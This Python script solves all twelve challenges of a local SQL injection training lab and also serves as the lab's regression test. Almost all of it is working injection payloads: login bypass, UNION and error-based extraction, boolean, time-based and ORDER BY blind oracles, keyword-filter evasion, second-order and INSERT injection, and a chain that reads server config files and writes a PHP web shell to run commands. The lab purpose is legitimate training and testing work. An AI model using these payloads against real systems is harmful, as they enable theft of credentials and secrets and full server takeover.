#!/usr/bin/env python3
"""Solves every challenge of the SQL injection lab the intended way, over HTTP only.

    python3 labs/sql-injection/tests/solve.py                 # all twelve
    python3 labs/sql-injection/tests/solve.py sort signup     # only these

It is the lab's regression test and, read top to bottom, a compact walkthrough. Spoilers.
"""
import os
import re
import sys
import time
import urllib.parse

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "..", "tests"))
from labkit import Client, binary_search_number, binary_search_text  # noqa: E402

LAB = "sql-injection"
SHOP = os.environ.get("SQLI_SHOP_URL", "http://127.0.0.1:8110")
TRADE = os.environ.get("SQLI_TRADE_URL", "http://127.0.0.1:8111")
URLS = [SHOP, TRADE]


def need(condition, message):
    if not condition:
        raise AssertionError(message)


# 1 ---------------------------------------------------------------------------------------
def staff_signin():
    """Login query built by concatenation. The first row is a packer, so aim at the role."""
    first = Client(SHOP).post("/staff/login", {"username": "' OR 1=1-- -", "password": "x"})
    need("role <span class=\"tag\">packer</span>" in first.text, "OR 1=1 should land on the first row, a packer")
    need(first.flag() is None, "a packer must not see the manager notice")

    reply = Client(SHOP).post("/staff/login", {"username": "' OR role='manager'-- -", "password": "x"})
    need("Till float" in reply.text, "manager notice board not reached")
    return reply.flag()


# 2 ---------------------------------------------------------------------------------------
def search():
    """UNION in a LIKE '%...%'. Four columns; the second and fourth are printed."""
    web = Client(SHOP)
    need(web.get("/search", {"q": "' ORDER BY 4-- -"}).status == 200, "ORDER BY 4 should work")
    need(web.get("/search", {"q": "' ORDER BY 5-- -"}).status == 500, "ORDER BY 5 should fail")
    tables = web.get("/search", {"q": "zz' UNION SELECT 1,table_name,3,4 FROM information_schema.tables WHERE table_schema=database()-- -"})
    need("promo_codes" in tables.text, "promo_codes not listed")
    return web.get("/search", {"q": "zz' UNION SELECT 1,code,3,note FROM promo_codes-- -"}).flag()


# 3 ---------------------------------------------------------------------------------------
def stock_badge():
    """Numeric parameter, nothing printed except the database error: error-based."""
    web = Client(SHOP)
    leak = lambda expr: web.get("/product", {"id": "1 AND extractvalue(1,concat(0x7e,(%s)))" % expr}).text
    tables = leak("SELECT group_concat(table_name) FROM information_schema.tables WHERE table_schema=database()")
    need("~inventory,suppliers" in tables, "tables not leaked through the error")
    # the error shows 32 characters at most, so long lists are read one item at a time
    column = leak("SELECT column_name FROM information_schema.columns WHERE table_name='suppliers' LIMIT 3,1")
    need("~portal_password" in column, "portal_password not found")
    found = re.search(r"~(FLAG\{[^'&]+\})", leak("SELECT portal_password FROM suppliers LIMIT 1"))
    return found.group(1) if found else None


# 4 ---------------------------------------------------------------------------------------
def handle_check():
    """One bit per request: is the handle available or not. Boolean-based blind."""
    web = Client(SHOP)
    target = "(SELECT api_key FROM members WHERE username='admin')"

    def true(condition):
        reply = web.get("/api/handle", {"u": "no-such-handle' OR (%s)-- -" % condition})
        return reply.json().get("available") is False

    need(true("1=1") and not true("1=2"), "boolean oracle not working")
    length = binary_search_number(lambda n: true("LENGTH(%s)>%d" % (target, n)))
    return binary_search_text(lambda pos, mid: true("ASCII(SUBSTRING(%s,%d,1))>%d" % (target, pos, mid)), length)


# 5 ---------------------------------------------------------------------------------------
def visitor_cookie():
    """The visitor cookie reaches a query whose result is never used: time-based blind."""
    web = Client(SHOP)
    target = "(SELECT postback_secret FROM ad_partners WHERE name='clickhaus')"
    delay = 0.3

    def true(condition):
        # the derived table makes SLEEP run once, not once per row of the visitors table
        payload = "x' OR (SELECT 1 FROM (SELECT IF((%s),SLEEP(%s),0))t)-- -" % (condition, delay)
        cookie = "tw_vid=" + urllib.parse.quote(payload, safe="")
        return web.get("/about", headers={"Cookie": cookie}).seconds > delay * 0.8

    need(true("1=1") and not true("1=2"), "timing oracle not working")
    length = binary_search_number(lambda n: true("LENGTH(%s)>%d" % (target, n)))
    return binary_search_text(lambda pos, mid: true("ASCII(SUBSTRING(%s,%d,1))>%d" % (target, pos, mid)), length)


# 6 ---------------------------------------------------------------------------------------
def sort():
    """ORDER BY takes the parameter as it comes. No UNION here: make the order answer yes or no."""
    web = Client(SHOP)
    target = "(SELECT v FROM settings WHERE k='payments.webhook_secret')"

    def first_product(order):
        page = web.get("/shop", {"cat": "switches", "sort": order})
        need(page.status == 200, "sort expression rejected: %s" % order)
        return re.search(r"<h3>(.*?)</h3>", page.text).group(1)

    by_price, by_name = first_product("price"), first_product("name")
    need(by_price != by_name, "the two orders must differ for the oracle to work")

    def true(condition):
        return first_product("(CASE WHEN (%s) THEN price ELSE name END)" % condition) == by_price

    need(true("1=1") and not true("1=2"), "ordering oracle not working")
    length = binary_search_number(lambda n: true("LENGTH(%s)>%d" % (target, n)))
    return binary_search_text(lambda pos, mid: true("ASCII(SUBSTRING(%s,%d,1))>%d" % (target, pos, mid)), length)


# 7 ---------------------------------------------------------------------------------------
def signup():
    """The <select> value goes into the INSERT untouched: add a value and choose your own tier."""
    web = Client(SHOP)
    name = "solver%d" % int(time.time() * 1000)
    made = web.post("/account/register", {"username": name, "email": name + "@example.test", "password": "correct-horse",
                                         "heard": "friend', 'insider')-- -"})
    need("Account created" in made.text, "registration with the injected tier failed")
    web.post("/account/login", {"username": name, "password": "correct-horse"})
    drops = web.get("/account/insider")
    need(drops.status == 200, "the account is not on the insider tier")
    return drops.flag()


# 8 ---------------------------------------------------------------------------------------
def order_tracker():
    """A filter blocks blanks and deletes union/select/and/or once. Nest the words, use /**/."""
    web = Client(SHOP)
    need(web.get("/track", {"ref": "x' union select 1,2,3,4#"}).status == 403, "blanks should be blocked")
    plain = web.get("/track", {"ref": "x'/**/union/**/select/**/1,2,3,4#"})
    need(plain.status == 500, "the stripped keywords should leave a broken query")
    tables = web.get("/track", {"ref": "x'/**/uniunionon/**/selselectect/**/1,group_concat(table_name),3,4/**/from/**/"
                                         "infoorrmation_schema.tables/**/where/**/table_schema=database()#"})
    need("carrier_portals" in tables.text, "carrier_portals not listed")
    return web.get("/track", {"ref": "x'/**/uniunionon/**/selselectect/**/1,passwoorrd,3,4/**/from/**/carrier_poorrtals/**/"
                                      "where/**/carrier='SwiftParcel'#"}).flag()


# 9 ---------------------------------------------------------------------------------------
def my_orders():
    """Second order: the username is stored safely and concatenated later, on another page."""
    def orders_as(username):
        web = Client(SHOP)
        made = web.post("/account/register", {"username": username, "email": "second@example.test",
                                             "password": "correct-horse", "heard": "other"})
        need("Account created" in made.text, "could not register %r" % username)
        web.post("/account/login", {"username": username, "password": "correct-horse"})
        return web.get("/account/orders")

    tag = "zz%d" % int(time.time() * 1000)
    need(orders_as(tag + "'").status == 500, "a quote in the stored username should break My orders")
    tables = orders_as(tag + "a' UNION SELECT table_name,2,3,4 FROM information_schema.tables WHERE table_schema=database()-- -")
    need("gift_cards" in tables.text, "gift_cards not listed")
    return orders_as(tag + "b' UNION SELECT code,balance,issued_to,4 FROM gift_cards-- -").flag()


# 10 --------------------------------------------------------------------------------------
def shop_pulse():
    """The User-Agent lands in an INSERT. Add a second row whose visible column is a subquery."""
    agent = "Mozilla/5.0', NOW()), ((SELECT share_token FROM dashboards WHERE id=1), 'x"
    Client(SHOP, agent=agent).get("/about")
    return Client(SHOP).get("/pulse").flag()


# 11 --------------------------------------------------------------------------------------
def pickup_api():
    """JSON in, PostgreSQL behind, errors returned to the caller."""
    web = Client(SHOP)
    ask = lambda sku: web.request("POST", "/api/pickup", json_body={"sku": sku})
    need("unterminated quoted string" in ask("'").text, "expected a PostgreSQL syntax error")
    version = ask("' AND 1=CAST(version() AS int)--").text
    need("PostgreSQL" in version, "version() should identify the engine")
    tables = ask("' AND 1=CAST((SELECT string_agg(table_name,',') FROM information_schema.tables WHERE table_schema='public') AS int)--").text
    need("api_clients" in tables, "api_clients not listed")
    return ask("' AND 1=CAST((SELECT secret FROM api_clients WHERE name='pickup-kiosk') AS int)--").flag()


# 12 --------------------------------------------------------------------------------------
def trade_portal():
    """From the injection to a shell: FILE privilege, find the web root, write a script, run it."""
    web = Client(TRADE)
    inject = lambda select: web.get("/pricelist", {"cat": "-1 UNION SELECT %s-- -" % select})

    privileges = inject("1,group_concat(privilege_type),3,4 FROM information_schema.user_privileges").text
    need("FILE" in privileges, "the account should hold the FILE privilege")
    need("FLAG{" not in inject("LOAD_FILE('/flag.txt'),2,3,4").text, "the flag must not be readable through the database")

    vhost = inject("LOAD_FILE('/etc/apache2/sites-enabled/000-default.conf'),2,3,4").text
    root = re.search(r"DocumentRoot\s+(\S+)", vhost)
    need(root, "could not read the virtual host")
    name = "s%d.php" % int(time.time() * 1000)
    inject("'<?php system($_GET[\"c\"]); ?>','','','' INTO OUTFILE '%s/exports/%s'" % (root.group(1), name))
    return web.get("/exports/" + name, {"c": "cat /flag.txt"}).flag()


CHALLENGES = [
    ("staff-signin", staff_signin), ("search", search), ("stock-badge", stock_badge),
    ("handle-check", handle_check), ("visitor-cookie", visitor_cookie), ("sort", sort),
    ("signup", signup), ("order-tracker", order_tracker), ("my-orders", my_orders),
    ("shop-pulse", shop_pulse), ("pickup-api", pickup_api), ("trade-portal", trade_portal),
]


# What must NOT work: each feature's database account stops at its own data.
def isolation():
    problems = []
    web = Client(SHOP)
    other = web.get("/search", {"q": "zz' UNION SELECT 1,body,3,4 FROM shop_staff.notices-- -"})
    if other.status != 500 or other.flag():
        problems.append("search can read the staff database")
    files = web.get("/search", {"q": "zz' UNION SELECT 1,LOAD_FILE('/etc/passwd'),3,4-- -"})
    if "root:" in files.text:
        problems.append("search can read files")
    pg = web.request("POST", "/api/pickup", json_body={"sku": "' AND 1=CAST(pg_read_file('/etc/passwd') AS int)--"})
    if "root:" in pg.text:
        problems.append("the warehouse account can read files")
    seen = Client(TRADE).get("/pricelist", {"cat": "-1 UNION SELECT LOAD_FILE('/var/lib/websec/seed/trade-portal'),2,3,4-- -"})
    if seen.flag():
        problems.append("the trade database can read the flag seed")
    return problems


def solve_all(only=None):
    results = []
    for slug, solver in CHALLENGES:
        if only and slug not in only:
            continue
        start = time.monotonic()
        try:
            flag = solver()
            error = None if flag else "no flag in the response"
        except Exception as err:  # keep going: one broken challenge must not hide the rest
            flag, error = None, "%s: %s" % (type(err).__name__, err)
        results.append((slug, flag, time.monotonic() - start, error))
    if not only:
        for problem in isolation():
            results.append(("isolation", None, 0.0, problem))
    return results


if __name__ == "__main__":
    failed = False
    for slug, flag, seconds, error in solve_all(set(sys.argv[1:])):
        failed = failed or error is not None
        print("%-4s %-16s %-24s %5.1fs  %s" % ("FAIL" if error else "ok", slug, flag or "-", seconds, error or ""))
    sys.exit(1 if failed else 0)
